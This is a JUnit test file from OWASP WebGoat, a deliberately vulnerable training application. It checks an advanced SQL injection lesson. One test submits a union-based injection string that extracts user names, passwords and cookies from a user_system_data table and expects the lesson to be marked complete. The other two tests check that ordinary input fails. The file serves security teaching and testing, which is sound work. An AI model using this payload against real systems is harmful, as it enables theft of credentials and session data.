/*
 * SPDX-FileCopyrightText: Copyright © 2024 WebGoat authors
 * SPDX-License-Identifier: GPL-2.0-or-later
 */
package org.owasp.webgoat.lessons.sqlinjection.advanced;

import static org.hamcrest.CoreMatchers.is;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.jsonPath;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.status;

import org.junit.jupiter.api.Test;
import org.owasp.webgoat.container.plugins.LessonTest;
import org.springframework.test.web.servlet.request.MockMvcRequestBuilders;

class SqlInjectionLesson6aTest extends LessonTest {

  @Test
  void unionBasedInjectionShouldSucceed() throws Exception {
    mockMvc
        .perform(
            MockMvcRequestBuilders.post("/SqlInjectionAdvanced/attack6a")
                .param(
                    "userid_6a",
                    "Smith' union select userid,user_name, password,cookie,cookie, cookie,userid"
                        + " from user_system_data --"))
        .andExpect(status().isOk())
        .andExpect(jsonPath("lessonCompleted", is(true)));
  }

  @Test
  void normalQueryShouldFail() throws Exception {
    mockMvc
        .perform(
            MockMvcRequestBuilders.post("/SqlInjectionAdvanced/attack6a")
                .param("userid_6a", "Smith"))
        .andExpect(status().isOk())
        .andExpect(jsonPath("lessonCompleted", is(false)));
  }

  @Test
  void emptyQueryShouldFail() throws Exception {
    mockMvc
        .perform(
            MockMvcRequestBuilders.post("/SqlInjectionAdvanced/attack6a")
                .param("userid_6a", "nonexistent"))
        .andExpect(status().isOk())
        .andExpect(jsonPath("lessonCompleted", is(false)));
  }
}
